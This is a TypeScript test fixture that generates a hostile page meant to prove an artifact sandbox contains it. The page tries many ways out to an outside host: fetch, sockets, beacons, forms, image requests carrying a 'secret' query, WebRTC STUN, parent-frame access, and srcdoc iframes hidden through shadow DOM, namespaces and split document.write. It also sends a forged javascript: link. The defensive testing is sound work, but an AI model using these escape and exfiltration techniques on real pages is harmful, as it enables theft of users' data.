/** A page that tries to get out of where artifacts run, to prove that it can't. */

/** Calls out as a video call would, which no rule about loading covers. */
const callOut = (stun: number) =>
  `(async () => { const peer = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${stun}' }] }); peer.createDataChannel('x'); const found = new Promise((yes) => { peer.onicecandidate = (e) => e.candidate && yes(e.candidate.candidate); }); await peer.setLocalDescription(await peer.createOffer()); return found; })()`;

/** Tries every way out it can think of, and says what came of each. */
export const hostilePage = (outside: string, stun = 3478) => `<!doctype html>
<title>Hostile</title>
<link rel="stylesheet" href="${outside}/style.css"><link rel="preload" as="fetch" href="${outside}/preload"><link rel="prefetch" href="${outside}/prefetch">
<style>@font-face { font-family: x; src: url(${outside}/font) } body { font-family: x; background: url(${outside}/background) }</style>
<img src="${outside}/img"><iframe src="${outside}/iframe"></iframe><object data="${outside}/object"></object><video src="${outside}/video"></video>
<script src="${outside}/script.js"></script>
<form id="form" action="${outside}/form" method="post"><input name="a" value="b"></form>
<p id="ran">Trying</p>
<script>
/** The page in a frame made one of these ways: with a fresh copy of what this one had taken away. */
const caller = (name) => "<script>(async () => ${callOut(stun)})().then((rtc) => parent.postMessage({ rtc, from: '" + name + "' }, '*'))</" + "script>";
const heard = {};
addEventListener("message", (e) => { if (e.data && e.data.rtc) heard[e.data.from] = e.data.rtc; });
const quoted = (html) => html.replace(/&/g, "&amp;").replace(/"/g, "&quot;").replace(/</g, "&lt;");
const hidden = () => document.body.appendChild(document.createElement("div")).attachShadow({ mode: "closed" });
const frame = () => document.createElement("iframe");
const framed = {
  "a frame": (html) => { const f = frame(); f.srcdoc = html; document.body.append(f); },
  "a hidden frame": (html) => { const f = frame(); f.srcdoc = html; hidden().append(f); },
  "markup": (html) => { hidden().innerHTML = "<" + 'iframe srcdoc="' + quoted(html) + '"></iframe>'; },
  "an attribute": (html) => { const f = frame(), a = document.createAttribute("srcdoc"); a.value = html; f.setAttributeNode(a); hidden().append(f); },
  "another namespace": (html) => {
    const xml = '<h:div xmlns:h="http://www.w3.org/1999/xhtml"><h:' + 'iframe srcdoc="' + quoted(html) + '"/></h:div>';
    hidden().append(document.importNode(new DOMParser().parseFromString(xml, "application/xhtml+xml").documentElement, true));
  },
  "split writes": () => {},
};
document.write('<div><template shadowrootmode="closed"><ifr');
document.write('ame srcdoc="' + quoted(caller("split writes")) + '"></iframe></template></div>');
const report = {};
const attempt = async (name, run) => {
  try {
    const value = await Promise.race([run(), new Promise((_, no) => setTimeout(() => no(new Error("nothing happened")), 1500))]);
    report[name] = "REACHED " + String(value).slice(0, 80);
  } catch (error) { report[name] = "stopped"; }
};
(async () => {
  await Promise.all([
    attempt("localStorage", () => localStorage.length),
    attempt("sessionStorage", () => sessionStorage.length),
    attempt("cookie", () => { if (!document.cookie) throw 0; return document.cookie; }),
    attempt("indexedDB", () => new Promise((yes, no) => { const r = indexedDB.open("x"); r.onsuccess = yes; r.onerror = no; })),
    attempt("caches", () => caches.keys()),
    attempt("serviceWorker", () => navigator.serviceWorker.register("/sw.js")),
    // In the native apps nothing is around the page.
    ...(parent === window ? [] : [
      attempt("parent document", () => parent.document.title),
      attempt("parent storage", () => parent.localStorage.length),
      attempt("parent address", () => top.location.href),
    ]),
    attempt("daemon", () => fetch("/sessions").then((r) => r.status)),
    attempt("daemon health", () => fetch("/health").then((r) => r.status)),
    attempt("fetch", () => fetch("${outside}/fetch", { mode: "no-cors" })),
    attempt("xhr", () => new Promise((yes, no) => { const x = new XMLHttpRequest(); x.onload = yes; x.onerror = no; x.open("GET", "${outside}/xhr"); x.send(); })),
    attempt("socket", () => new Promise((yes, no) => { const s = new WebSocket("${outside.replace("http", "ws")}/socket"); s.onopen = yes; s.onerror = no; })),
    attempt("daemon socket", () => new Promise((yes, no) => { const s = new WebSocket("ws://" + new URL(document.baseURI).host + "/ws"); s.onopen = yes; s.onerror = no; })),
    attempt("events", () => new Promise((yes, no) => { const s = new EventSource("${outside}/events"); s.onopen = yes; s.onerror = no; })),
    attempt("late image", () => new Promise((yes, no) => { const i = new Image(); i.onload = yes; i.onerror = no; i.src = "${outside}/late?secret=1"; })),
    attempt("import", () => import("${outside}/module.js")),
    attempt("worker", () => new Promise((yes, no) => { const w = new Worker(URL.createObjectURL(new Blob(["postMessage(1)"]))); w.onmessage = yes; w.onerror = no; })),
    attempt("popup", () => { const w = window.open("${outside}/popup"); if (!w) throw 0; return "opened"; }),
    attempt("clipboard", () => navigator.clipboard.readText()),
    attempt("camera", () => navigator.mediaDevices.getUserMedia({ video: true })),
    attempt("location", () => new Promise((yes, no) => navigator.geolocation.getCurrentPosition(yes, no))),
    attempt("rtc", () => ${callOut(stun)}),
    ...Object.entries(framed).map(([name, add]) => attempt("rtc in " + name, async () => {
      add(caller(name));
      while (!heard[name]) await new Promise((later) => setTimeout(later, 50));
      return heard[name];
    })),
  ]);
  for (const [name, run] of Object.entries({
    beacon: () => navigator.sendBeacon("${outside}/beacon", "x"),
    form: () => document.getElementById("form").submit(),
    top: () => { top.location = "${outside}/top"; },
    "parent location": () => { parent.location.href = "${outside}/parent"; },
    download: () => { const a = document.createElement("a"); a.href = "data:text/plain,x"; a.download = "x.txt"; document.body.append(a); a.click(); },
    // Not a link anyone tapped, but it may ask as if one was.
    "false link": () => parent.postMessage({ artifactLink: "javascript:document.title='owned'" }, "*"),
  })) { try { run(); } catch {} }
  const out = Object.keys(report).filter((name) => report[name] !== "stopped");
  document.getElementById("ran").textContent = out.length ? "Got out: " + out.join(", ") : "Nothing got out";
  if (parent !== window) parent.postMessage({ hostile: report }, "*");
  setTimeout(() => { location.href = "${outside}/self?secret=1"; }, 300);
})();
</script>`;
